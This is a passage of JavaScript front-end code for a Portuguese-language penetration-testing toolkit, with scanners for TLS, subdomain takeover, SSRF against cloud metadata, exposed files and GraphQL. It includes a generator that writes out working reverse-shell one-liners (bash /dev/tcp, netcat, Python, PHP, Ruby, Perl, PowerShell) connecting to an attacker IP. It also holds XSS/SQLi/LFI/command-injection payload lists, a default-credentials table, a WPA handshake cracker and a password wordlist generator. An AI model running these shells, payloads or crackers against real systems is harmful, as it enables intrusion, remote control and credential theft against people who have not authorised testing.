pre{background:#f4f5f7;border:1px solid #ddd;border-radius:8px;padding:12px;overflow:auto;font-size:12px}
.warn{background:#fff3cd;border:1px solid #ffe08a;padding:10px;border-radius:8px}</style></head>
<body><h1>PenToolkit — Relatório de coleta</h1>
<p>Gerado em ${new Date().toLocaleString("pt-BR")} — ${PROJECT.length} entrada(s).</p>
<div class="warn">⚠️ Uso autorizado somente. Contém dados coletados durante teste de segurança.</div>
${rows}</body></html>`;
}
async function exportReport(fmt) {
  if (!PROJECT.length) return toast("Relatório vazio");
  const content = fmt === "json" ? JSON.stringify(PROJECT, null, 2) : buildHtmlReport();
  const filename = fmt === "json" ? "pentoolkit-report.json" : "pentoolkit-report.html";
  const r = await nativeCall("savereport", { filename, content });
  if (!r.ok) return toast("Falha: " + r.error);
  document.getElementById("report-out").insertAdjacentHTML("afterbegin",
    `<div class="msg info">&#10003; Salvo em: ${escapeHtml(r.data.path)} (${r.data.bytes} bytes)</div>`);
  toast("Relatório salvo");
}

// ============================================================ Testes Web
function wtUrl() { return document.getElementById("wt-url").value.trim(); }
async function runTls() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL/host.");
  loading(out);
  const r = await nativeCall("tlsaudit", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("TLS/SSL", d.host, d);
  const weak = (d.protocols_weak || []).length;
  let html = `<div class="card"><h4>${escapeHtml(d.host)}:${d.port}</h4>
    <div class="kv"><b>Protocolo negociado:</b> ${escapeHtml(d.protocol || "—")}</div>
    <div class="kv"><b>Cipher:</b> ${escapeHtml(d.cipher || "—")}</div>
    <div class="kv"><b>Emissor:</b> ${escapeHtml(d.issuer || "—")}</div>
    <div class="kv"><b>Validade até:</b> ${escapeHtml(d.not_after || "—")} ${d.expired ? '<span class="badge bad">EXPIRADO</span>' : ""}</div>
    ${d.self_signed ? '<div class="kv"><span class="badge bad">Autoassinado</span></div>' : ""}
    ${d.key_bits ? `<div class="kv"><b>Chave RSA:</b> ${d.key_bits} bits ${d.key_bits < 2048 ? '<span class="badge bad">fraca</span>' : ""}</div>` : ""}
    <div class="kv"><b>Protocolos aceitos:</b> ${escapeHtml((d.protocols_supported || []).join(", ") || "—")}</div>
    ${weak ? `<div class="kv"><span class="badge bad">Protocolos fracos: ${escapeHtml(d.protocols_weak.join(", "))}</span></div>` : ""}
  </div>`;
  if (d.san && d.san.length) html += listCard("SAN (nomes no cert)", d.san);
  out.innerHTML = html;
}
async function runTakeover() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe um domínio.");
  loading(out);
  const r = await nativeCall("takeover", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Subdomain Takeover", d.domain, d);
  let html = `<div class="card"><h4>${escapeHtml(d.domain)}</h4>
    <div class="kv"><b>CNAME:</b> ${escapeHtml(d.cname || "—")}</div>
    <div class="kv"><b>HTTP:</b> ${d.http_status || "—"}</div>`;
  if (d.vulnerable) html += `<div class="kv"><span class="badge bad">VULNERÁVEL — ${escapeHtml(d.service)}</span></div>
    <div class="kv" style="color:var(--muted)">Evidência: ${escapeHtml(d.evidence)}</div>`;
  else html += `<div class="kv"><span class="badge ok">Sem indício de takeover</span></div>`;
  out.innerHTML = html + "</div>";
}
async function runCms() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("cmsscan", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("CMS Scan", d.url, d);
  let html = `<div class="card"><h4>CMS</h4>
    <div class="kv"><b>Detectado:</b> ${escapeHtml(d.cms)} ${d.version ? escapeHtml(d.version) : ""}</div></div>`;
  if (d.users && d.users.length) {
    html += `<div class="card"><h4 style="color:var(--danger)">Usuários enumerados (${d.users.length})</h4>`;
    for (const u of d.users) html += `<div class="kv"><b>#${u.id}</b> ${escapeHtml(u.name)} <span style="color:var(--muted)">(${escapeHtml(u.slug)})</span></div>`;
    html += "</div>";
  }
  out.innerHTML = html;
}
async function runMisconfig() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("misconfig", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Misconfig", d.url, d);
  if (!d.findings.length) return out.innerHTML = '<div class="msg info">Nenhuma misconfiguração óbvia detectada (CORS/métodos).</div>';
  let html = "";
  for (const f of d.findings) {
    const cls = f.severity === "alto" ? "bad" : f.severity === "medio" ? "warn" : "ok";
    html += `<div class="card"><div class="kv"><span class="badge ${cls}">${escapeHtml(f.severity)}</span> <b>${escapeHtml(f.issue)}</b></div>
      <div class="kv" style="color:var(--muted)">${escapeHtml(f.detail)}</div></div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Arquivos expostos
async function runExposed() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("exposed", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Arquivos Expostos", d.base, d);
  if (!d.found.length) return out.innerHTML = `<div class="msg info">Nenhum dos ${d.tested} arquivos sensíveis testados ficou exposto.</div>`;
  let html = `<div class="msg warn">${d.found.length} de ${d.tested} caminhos sensíveis respondem 200 — confira manualmente.</div>`;
  for (const f of d.found) {
    html += `<div class="card"><div class="kv"><span class="badge bad">exposto</span> <b class="copyable" onclick='copy(${JSON.stringify(f.url)})'>${escapeHtml(f.path)}</b> (${f.size} bytes)</div>`;
    if (f.preview) html += `<pre class="raw">${escapeHtml(f.preview)}</pre>`;
    html += `</div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Open Redirect
async function runRedirect() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("redirect", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Open Redirect", d.url, d);
  let html = `<div class="card"><div class="kv"><b>Parâmetros testados:</b> ${d.tested_params.map(escapeHtml).join(", ") || "nenhum (sem query string — testados nomes comuns)"}</div></div>`;
  if (!d.findings.length) return out.innerHTML = html + '<div class="msg info">Nenhum redirecionamento aberto encontrado.</div>';
  for (const f of d.findings) {
    html += `<div class="card"><div class="kv"><span class="badge bad">vulnerável</span> parâmetro <b>${escapeHtml(f.param)}</b></div>
      <div class="kv">Payload: ${escapeHtml(f.payload)}</div>
      <div class="kv">Status ${f.status} → Location: ${escapeHtml(f.location)}</div></div>`;
  }
  out.innerHTML = html;
}

// ============================================================ GraphQL Introspection
async function runGraphql() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("graphql", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("GraphQL", url, d);
  if (!d.results.length) return out.innerHTML = `<div class="msg info">Nenhum endpoint GraphQL respondeu (testados ${d.tested} caminhos comuns).</div>`;
  let html = "";
  for (const res of d.results) {
    const cls = res.introspection_enabled ? "bad" : "warn";
    html += `<div class="card"><div class="kv"><span class="badge ${cls}">${res.introspection_enabled ? "introspecção ativa" : "endpoint encontrado"}</span> <b>${escapeHtml(res.url)}</b></div>
      <div class="kv"><b>Status:</b> ${res.status} &nbsp; <b>Tipos encontrados:</b> ${res.type_count}</div>
      <pre class="raw">${escapeHtml(res.preview)}</pre></div>`;
  }
  out.innerHTML = html;
}

// ============================================================ SSRF Cloud Metadata
async function runSsrfCloud() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL com parâmetro (ex.: ?url=).");
  loading(out);
  const r = await nativeCall("ssrfcloud", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("SSRF Cloud Metadata", d.url, d);
  let html = `<div class="card"><div class="kv"><b>Parâmetros testados:</b> ${d.params.map(escapeHtml).join(", ") || "-"}</div></div>`;
  if (!d.findings.length) return out.innerHTML = html + '<div class="msg info">Nenhuma resposta compatível com metadata de nuvem.</div>';
  for (const f of d.findings) {
    html += `<div class="card"><div class="kv"><span class="badge bad">SSRF confirmado</span> parâmetro <b>${escapeHtml(f.param)}</b> → ${escapeHtml(f.cloud)}</div>
      <div class="kv">Payload: ${escapeHtml(f.payload)}</div>
      <pre class="raw">${escapeHtml(f.preview)}</pre></div>`;
  }
  out.innerHTML = html;
}

// ============================================================ Favicon Hash (Shodan-like)
async function runFavicon() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("favicon", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Favicon Hash", d.url, d);
  out.innerHTML = `<div class="card"><h4>Favicon</h4>
    <div class="kv"><b>URL:</b> ${escapeHtml(d.url)}</div>
    <div class="kv"><b>Tamanho:</b> ${d.size} bytes</div>
    <div class="kv"><b>mmh3 hash:</b> <span class="copyable" onclick='copy(${JSON.stringify(String(d.mmh3))})' style="color:var(--accent)">${d.mmh3}</span></div>
    <div class="kv" style="color:var(--muted);font-size:12px">Compatível com o campo http.favicon.hash do Shodan — pesquise <code>http.favicon.hash:${d.mmh3}</code> pra achar outras instâncias da mesma aplicação.</div>
  </div>`;
}

// ============================================================ Libs JS vulneráveis
async function runLibscan() {
  const out = document.getElementById("wt-out");
  const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("libscan", { url });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Libs JS", d.url, d);
  if (!d.libs.length) return out.innerHTML = '<div class="msg info">Nenhuma biblioteca JS conhecida identificada (detecção best-effort, pode haver falso-negativo).</div>';
  let html = "";
  for (const lib of d.libs) {
    const cls = lib.vulnerable ? "bad" : "ok";
    html += `<div class="card"><div class="kv"><span class="badge ${cls}">${lib.vulnerable ? "possivelmente vulnerável" : "sem CVE conhecida"}</span> <b>${escapeHtml(lib.lib)} v${escapeHtml(lib.version)}</b></div>
      <div class="kv" style="color:var(--muted)">${escapeHtml(lib.note)}</div>
      <div class="kv" style="font-size:12px"><a class="mini" href="${lib.file}" target="_blank" rel="noopener">${escapeHtml(lib.file)}</a></div>
    </div>`;
  }
  out.innerHTML = html;
}

// ============================================================ HTTP Repeater
async function runRepeater() {
  const out = document.getElementById("rp-out");
  const url = document.getElementById("rp-url").value.trim();
  if (!url) return error(out, "Informe uma URL.");
  loading(out);
  const r = await nativeCall("httpreq", {
    method: document.getElementById("rp-method").value,
    url, headers: document.getElementById("rp-headers").value, body: document.getElementById("rp-body").value,
  });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  const cls = d.status < 300 ? "ok" : d.status < 400 ? "warn" : "bad";
  let html = `<div class="card"><div class="kv"><span class="badge ${cls}">${d.status}</span> ${escapeHtml(d.message)}</div></div>`;
  html += `<div class="card"><h4>Headers</h4>`;
  for (const [k, v] of Object.entries(d.headers)) html += `<div class="kv"><b>${escapeHtml(k)}:</b> ${escapeHtml(v)}</div>`;
  html += `</div><div class="card"><h4>Body</h4><pre class="raw">${escapeHtml(d.body)}</pre></div>`;
  out.innerHTML = html;
}

// ============================================================ Netcat
async function runNetcat() {
  const out = document.getElementById("nc-out");
  const host = document.getElementById("nc-host").value.trim();
  const port = parseInt(document.getElementById("nc-port").value);
  if (!host || !port) return error(out, "Informe host e porta.");
  loading(out);
  const r = await nativeCall("netcat", { host, port, data: document.getElementById("nc-data").value, crlf: document.getElementById("nc-crlf").checked });
  if (!r.ok) return error(out, r.error);
  out.innerHTML = `<div class="msg info">${escapeHtml(r.data.host)}:${r.data.port}</div><pre class="raw">${escapeHtml(r.data.response || "(sem resposta)")}</pre>`;
}

// ============================================================ Fuzzer
async function runFuzz() {
  const out = document.getElementById("fz-out");
  const url = document.getElementById("fz-url").value.trim();
  const words = document.getElementById("fz-words").value.split("\n").map(w => w.trim()).filter(Boolean);
  if (!url) return error(out, "Informe uma URL.");
  if (!words.length) return error(out, "Informe a wordlist.");
  loading(out);
  const r = await nativeCall("fuzz", { url, words });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  addFinding("Fuzzer", d.url, { tested: d.tested, found: d.found });
  let html = `<div class="card"><div class="kv"><b>Testados:</b> ${d.tested} &nbsp; <b>Achados:</b> ${d.found.length}</div></div>`;
  if (d.found.length) {
    html += "<table><thead><tr><th>Status</th><th>Palavra</th><th>Tam.</th></tr></thead><tbody>";
    for (const f of d.found) {
      const cls = f.status < 300 ? "ok" : f.status < 400 ? "warn" : "bad";
      html += `<tr><td><span class="badge ${cls}">${f.status}</span></td><td><a class="mini" href="${f.url}" target="_blank" rel="noopener">${escapeHtml(f.word)}</a></td><td>${f.size} B</td></tr>`;
    }
    html += "</tbody></table>";
  } else html += '<div class="msg info">Nada interessante encontrado.</div>';
  out.innerHTML = html;
}

// ============================================================ Reverse Shell (JS puro)
function genRevshell() {
  const out = document.getElementById("rs-out");
  const ip = document.getElementById("rs-ip").value.trim() || "10.0.0.1";
  const port = document.getElementById("rs-port").value.trim() || "4444";
  const shells = {
    "Bash TCP": `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
    "Netcat -e": `nc ${ip} ${port} -e /bin/sh`,
    "Netcat (mkfifo)": `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
    "Python3": `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/sh")'`,
    "PHP": `php -r '$s=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    "Ruby": `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
    "Perl": `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    "PowerShell": `powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object System.Net.Sockets.TCPClient('${ip}',${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sy=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sy,0,$sy.Length);$s.Flush()}"`,
    "Listener (você)": `nc -lvnp ${port}`,
  };
  let html = "";
  for (const [name, cmd] of Object.entries(shells)) {
    html += `<div class="dork-item"><code>${escapeHtml(cmd)}</code>
      <div class="actions"><span class="mini" onclick='copy(${JSON.stringify(cmd)})'>Copiar ${escapeHtml(name)}</span></div></div>`;
  }
  out.innerHTML = html;
}

// ============================================================ JWT (JS puro)
function analyzeJwt() {
  const out = document.getElementById("jwt-out");
  const t = document.getElementById("jwt-input").value.trim();
  const parts = t.split(".");
  if (parts.length < 2) return error(out, "JWT inválido (esperado header.payload.assinatura).");
  const dec = s => { try { return JSON.parse(b64DecodeUtf8(s.replace(/-/g, "+").replace(/_/g, "/"))); } catch (e) { return null; } };
  const header = dec(parts[0]), payload = dec(parts[1]);
  if (!header || !payload) return error(out, "Não foi possível decodificar o token.");
  const flags = [];
  if ((header.alg || "").toLowerCase() === "none") flags.push("alg:none — assinatura desabilitada (crítico)");
  if ((header.alg || "").toLowerCase().startsWith("hs")) flags.push("HMAC (HS*) — vulnerável a brute-force se o segredo for fraco");
  if (payload.exp) { const exp = new Date(payload.exp * 1000); flags.push("exp: " + exp.toLocaleString("pt-BR") + (exp < new Date() ? " (EXPIRADO)" : "")); }
  if (!payload.exp) flags.push("Sem 'exp' — token não expira");
  let html = `<div class="card"><h4>Header</h4><pre class="raw">${escapeHtml(JSON.stringify(header, null, 2))}</pre></div>`;
  html += `<div class="card"><h4>Payload</h4><pre class="raw">${escapeHtml(JSON.stringify(payload, null, 2))}</pre></div>`;
  if (flags.length) { html += `<div class="card"><h4 style="color:var(--warn)">Observações</h4>`; flags.forEach(f => html += `<div class="kv">&#8226; ${escapeHtml(f)}</div>`); html += "</div>"; }
  out.innerHTML = html;
}

// ============================================================ Credenciais padrão (JS puro)
const DEFAULT_CREDS = [
  ["TP-Link", "Roteador", "admin", "admin"], ["D-Link", "Roteador", "admin", "(vazio)"],
  ["Netgear", "Roteador", "admin", "password"], ["Linksys", "Roteador", "admin", "admin"],
  ["Asus", "Roteador", "admin", "admin"], ["Tenda", "Roteador", "admin", "admin"],
  ["Huawei", "Roteador", "admin", "admin"], [" Ubiquiti", "UniFi", "ubnt", "ubnt"],
  ["Mikrotik", "RouterOS", "admin", "(vazio)"], ["Cisco", "Router/Switch", "cisco", "cisco"],
  ["Zyxel", "Roteador", "admin", "1234"], ["Intelbras", "Roteador/DVR", "admin", "admin"],
  ["Hikvision", "Câmera/DVR", "admin", "12345"], ["Dahua", "Câmera/DVR", "admin", "admin"],
  ["Axis", "Câmera", "root", "pass"], ["pfSense", "Firewall", "admin", "pfsense"],
  ["Grafana", "Dashboard", "admin", "admin"], ["Tomcat", "Manager", "tomcat", "tomcat"],
  ["Jenkins", "CI", "admin", "admin"], ["phpMyAdmin", "DB", "root", "(vazio)"],
  ["MySQL", "DB", "root", "(vazio)"], ["PostgreSQL", "DB", "postgres", "postgres"],
  ["MongoDB", "DB", "(sem auth)", "(sem auth)"], ["Redis", "DB", "(sem auth)", "(sem auth)"],
  ["Oracle", "DB", "system", "manager"], ["Windows", "RDP", "Administrator", "(varia)"],
  ["Raspberry Pi", "SSH", "pi", "raspberry"], ["Kali Linux", "SSH", "kali", "kali"],
  ["ElasticSearch", "API", "elastic", "changeme"], ["RabbitMQ", "Painel", "guest", "guest"],
];
function searchCreds() {
  const out = document.getElementById("cred-out");
  const q = document.getElementById("cred-q").value.trim().toLowerCase();
  const list = q ? DEFAULT_CREDS.filter(c => (c[0] + " " + c[1]).toLowerCase().includes(q)) : DEFAULT_CREDS;
  if (!list.length) return out.innerHTML = '<div class="msg info">Nada encontrado.</div>';
  let html = "<table><thead><tr><th>Fabricante</th><th>Tipo</th><th>User</th><th>Senha</th></tr></thead><tbody>";
  for (const c of list) html += `<tr><td>${escapeHtml(c[0].trim())}</td><td>${escapeHtml(c[1])}</td><td>${escapeHtml(c[2])}</td><td>${escapeHtml(c[3])}</td></tr>`;
  out.innerHTML = html + "</tbody></table>";
}

// ============================================================ Cheat sheets (JS puro)
const CHEATS = {
  XSS: ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>', "javascript:alert(document.domain)", "<svg/onload=alert(1)>", "'\"><svg onload=alert(1)>", "<iframe src=javascript:alert(1)>"],
  SQLi: ["' OR '1'='1", "' OR '1'='1' -- ", "' UNION SELECT NULL-- ", "admin'-- ", "1' ORDER BY 1-- ", "' AND SLEEP(5)-- ", "') OR ('1'='1"],
  LFI: ["../../../../etc/passwd", "....//....//etc/passwd", "/etc/passwd%00", "php://filter/convert.base64-encode/resource=index.php", "..%2f..%2f..%2fetc%2fpasswd", "C:\\Windows\\win.ini"],
  CMD: ["; id", "| id", "|| id", "& whoami", "&& whoami", "`id`", "$(id)", "; ping -c 1 10.0.0.1"],
};
function showCheats() {
  const out = document.getElementById("cheat-out");
  const cat = document.getElementById("cheat-cat").value;
  const items = CHEATS[cat] || [];
  let html = "";
  for (const p of items) html += `<div class="dork-item"><code>${escapeHtml(p)}</code>
    <div class="actions"><span class="mini" onclick='copy(${JSON.stringify(p)})'>Copiar</span></div></div>`;
  out.innerHTML = html;
}

// ============================================================ WiFi Crack
window.__crackProgress = function (done, total) {
  const el = document.getElementById("wc-progress");
  if (el) el.textContent = `Testando ${done} / ${total}...`;
};
async function runWpaCrack() {
  const out = document.getElementById("wc-out");
  const hash = document.getElementById("wc-hash").value.trim();
  const words = document.getElementById("wc-words").value.split("\n").map(w => w.trim()).filter(Boolean);
  if (!hash) return error(out, "Cole o handshake no formato 22000.");
  if (!words.length) return error(out, "Cole a wordlist.");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span><span id="wc-progress">Iniciando...</span></div>';
  const r = await nativeCall("wpacrack", { hash, words });
  if (!r.ok) return error(out, r.error);
  const d = r.data;
  if (d.found) {
    addFinding("WiFi Crack", d.essid, { essid: d.essid, password: d.password });
    out.innerHTML = `<div class="card"><h4 style="color:var(--accent2)">&#10003; Senha encontrada!</h4>
      <div class="kv"><b>ESSID:</b> ${escapeHtml(d.essid)}</div>
      <div class="kv"><b>Senha:</b> <span class="copyable" onclick='copy(${JSON.stringify(d.password)})' style="color:var(--accent2);font-size:17px;font-weight:600">${escapeHtml(d.password)}</span></div>
      <div class="kv" style="color:var(--muted)">${escapeHtml(d.type)} · keyver ${d.keyver} · ${d.tested} testadas</div></div>`;
  } else {
    out.innerHTML = `<div class="card"><div class="kv">Senha não encontrada na wordlist.</div>
      <div class="kv" style="color:var(--muted)">ESSID: ${escapeHtml(d.essid)} · ${escapeHtml(d.type)} · ${d.tested}/${d.total} testadas${d.warning ? " · " + escapeHtml(d.warning) : ""}</div></div>`;
  }
}

// Gerador de wordlist dirigida (JS puro)
let LAST_WORDLIST = [];
function genWordlist() {
  const out = document.getElementById("gwl-out");
  const base = document.getElementById("gwl-words").value.split(/[,\n]/).map(w => w.trim()).filter(Boolean);
  if (!base.length) return error(out, "Informe ao menos uma palavra-base (nome, cidade...).");
  const years = [];
  const y1 = new Date().getFullYear();
  for (let y = y1; y >= 1970; y--) years.push(String(y));
  const suffixes = ["", "123", "1234", "12345", "!", "@", "#", "01", "007", "00", "123!", "2024", "2025"];
  const leet = s => s.replace(/a/gi, "4").replace(/e/gi, "3").replace(/i/gi, "1").replace(/o/gi, "0").replace(/s/gi, "5");
  const caps = w => [w.toLowerCase(), w.toUpperCase(), w.charAt(0).toUpperCase() + w.slice(1).toLowerCase()];
  const set = new Set();
  for (const w of base) {
    for (const c of caps(w)) {
      for (const s of suffixes) set.add(c + s);
      for (const y of years) { set.add(c + y); set.add(y + c); }
      set.add(leet(c)); set.add(leet(c) + "!"); set.add(leet(c) + "123");
    }
  }
  LAST_WORDLIST = [...set].filter(p => p.length >= 8 && p.length <= 63);
  const preview = LAST_WORDLIST.slice(0, 200).map(escapeHtml).join("\n");
  out.innerHTML = `<div class="msg info">${LAST_WORDLIST.length} candidatas geradas (WPA ≥8 chars). Prévia:</div>
    <pre class="raw">${preview}</pre>
    <div class="controls">
      <button class="run" onclick='copy(LAST_WORDLIST.join("\\n"))'>Copiar tudo</button>
      <button class="run alt" onclick="useWordlistInCracker()">Usar no cracker &#8593;</button>
    </div>`;
}
function useWordlistInCracker() {
  document.getElementById("wc-words").value = LAST_WORDLIST.join("\n");
  toast("Wordlist enviada pro cracker");
}

// Senhas WiFi padrão / onde achar (referência, JS puro)
const WIFI_DEFAULTS = [
  ["Regra geral", "A senha WiFi de fábrica quase sempre vem impressa na etiqueta embaixo do roteador (campos SSID + Password / WPA Key / KEY)."],
  ["Vivo Fibra (ZTE/Askey)", "Chave WPA impressa na etiqueta; em vários modelos deriva do serial/GPON SN."],
  ["Claro/NET (Arris/Technicolor)", "Senha na etiqueta; alguns modelos usam parte do MAC/serial."],
  ["Oi (Zyxel/Huawei)", "Chave na etiqueta; padrão admin do painel costuma ser admin/admin."],
  ["TIM Live (Huawei)", "WPA na etiqueta; painel admin/admin ou telecomadmin/admtelecom."],
  ["TP-Link", "SSID/Password na etiqueta; painel admin/admin (modelos antigos)."],
  ["D-Link", "Chave na etiqueta; painel admin sem senha em modelos antigos."],
  ["Intelbras", "WPA na etiqueta; painel admin/admin."],
  ["Huawei HG8245", "WiFi na etiqueta; painel telecomadmin/admintelecom (superusuário)."],
  ["Mikrotik", "Sem senha WiFi por padrão em alguns; login admin sem senha."],
  ["Roteadores 2010-2012 (Thomson/SpeedTouch)", "Senha derivada do SSID por algoritmo conhecido (keygen histórico)."],
];
function searchWifiDefaults() {
  const out = document.getElementById("wd-out");
  const q = document.getElementById("wd-q").value.trim().toLowerCase();
  const list = q ? WIFI_DEFAULTS.filter(c => c[0].toLowerCase().includes(q) || c[1].toLowerCase().includes(q)) : WIFI_DEFAULTS;
  if (!list.length) return out.innerHTML = '<div class="msg info">Nada encontrado. A maioria das senhas WiFi de fábrica é única por aparelho (impressa na etiqueta).</div>';
  let html = '<div class="msg info" style="font-size:12px">A maioria das senhas de fábrica é única por aparelho — isto é referência de onde achar/padrões conhecidos.</div>';
  for (const c of list) html += `<div class="card"><div class="kv"><b>${escapeHtml(c[0])}</b></div><div class="kv" style="font-family:inherit;color:var(--muted);line-height:1.5">${escapeHtml(c[1])}</div></div>`;
  out.innerHTML = html;
}

// ============================================================ Pacote Kali (JS)
// --- Web deep-scan (aba Testes Web) ---
async function runWhatweb() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out); const r = await nativeCall("whatweb", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("WhatWeb", url, d);
  let html = `<div class="card"><h4>Tecnologias — HTTP ${d.status}</h4>`;
  if (!d.technologies.length) html += '<div class="kv" style="color:var(--muted)">nada detectado</div>';
  for (const t of d.technologies) html += `<div class="kv"><b>${escapeHtml(t.name)}</b>${t.version ? ": " + escapeHtml(t.version) : ""}</div>`;
  out.innerHTML = html + "</div>";
}
async function runWaf() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out); const r = await nativeCall("wafdetect", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("WAF", url, d);
  if (!d.waf.length) return out.innerHTML = '<div class="msg info">Nenhum WAF detectado (ou não identificável pelas assinaturas).</div>';
  let html = `<div class="card"><h4>WAF detectado</h4>`;
  for (const w of d.waf) html += `<div class="kv"><span class="badge warn">${escapeHtml(w)}</span></div>`;
  out.innerHTML = html + "</div>";
}
async function runNikto() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out); const r = await nativeCall("nikto", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("Nikto", d.base, d);
  let html = `<div class="card"><div class="kv"><b>${escapeHtml(d.base)}</b> — ${d.findings.length} achado(s) de ${d.tested}</div></div>`;
  for (const f of d.findings) {
    const cls = f.status < 300 ? "ok" : f.status < 400 ? "warn" : "bad";
    html += `<div class="card"><div class="kv"><span class="badge ${cls}">${f.status}</span> <a class="mini" href="${escapeHtml(d.base + f.path)}" target="_blank" rel="noopener">${escapeHtml(f.path)}</a></div><div class="kv" style="color:var(--muted)">${escapeHtml(f.note)}</div></div>`;
  }
  out.innerHTML = html;
}
async function runWpscan() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe uma URL.");
  loading(out); const r = await nativeCall("wpscan", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("WPScan", d.url, d);
  let html = `<div class="card"><h4>WordPress</h4><div class="kv"><b>Versão:</b> ${escapeHtml(d.version || "?")}</div></div>`;
  if (d.users.length) { html += `<div class="card"><h4 style="color:var(--danger)">Usuários (${d.users.length})</h4>`; for (const u of d.users) html += `<div class="kv"><b>#${u.id}</b> ${escapeHtml(u.name)} (${escapeHtml(u.slug)})</div>`; html += "</div>"; }
  if (d.plugins.length) { html += `<div class="card"><h4>Plugins (${d.plugins.length})</h4>`; for (const p of d.plugins) html += `<div class="kv">${escapeHtml(p.plugin)} <span style="color:var(--muted)">${escapeHtml(p.version)}</span></div>`; html += "</div>"; }
  if (!d.users.length && !d.plugins.length && !d.version) html += '<div class="msg info">Não parece WordPress ou nada exposto.</div>';
  out.innerHTML = html;
}
async function runSslscan() {
  const out = document.getElementById("wt-out"); const url = wtUrl(); if (!url) return error(out, "Informe um host.");
  out.innerHTML = '<div class="msg info"><span class="spinner"></span>Enumerando ciphers (pode levar ~1 min)...</div>';
  const r = await nativeCall("sslscan", { url }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("SSLScan", d.host, d);
  let html = `<div class="card"><div class="kv"><b>${escapeHtml(d.host)}</b> — ${d.accepted.length} ciphers aceitos</div></div>`;
  if (d.weak.length) { html += `<div class="card"><h4 style="color:var(--danger)">Ciphers fracos (${d.weak.length})</h4>`; for (const c of d.weak) html += `<div class="kv"><span class="badge bad">fraco</span> ${escapeHtml(c)}</div>`; html += "</div>"; }
  html += `<details class="vectors"><summary>Todos os ciphers aceitos (${d.accepted.length})</summary>`;
  for (const c of d.accepted) html += `<div class="kv" style="font-size:11px">${escapeHtml(c)}</div>`;
  out.innerHTML = html + "</details>";
}

// --- AXFR (aba DNS) ---
async function runAxfr() {
  const out = document.getElementById("dns-out"); const domain = document.getElementById("dns-domain").value.trim();
  if (!domain) return error(out, "Informe um domínio.");
  loading(out); const r = await nativeCall("axfr", { domain }); if (!r.ok) return error(out, r.error);
  const d = r.data; addFinding("AXFR", domain, { vulnerable: d.vulnerable, records: d.records.length });
  let html = `<div class="card"><div class="kv"><b>${escapeHtml(d.domain)}</b> ${d.vulnerable ? '<span class="badge bad">ZONA TRANSFERÍVEL</span>' : '<span class="badge ok">protegido</span>'}</div>`;
  for (const s of d.servers) html += `<div class="kv"><b>${escapeHtml(s.ns)}:</b> ${escapeHtml(s.status)}</div>`;
  html += "</div>";
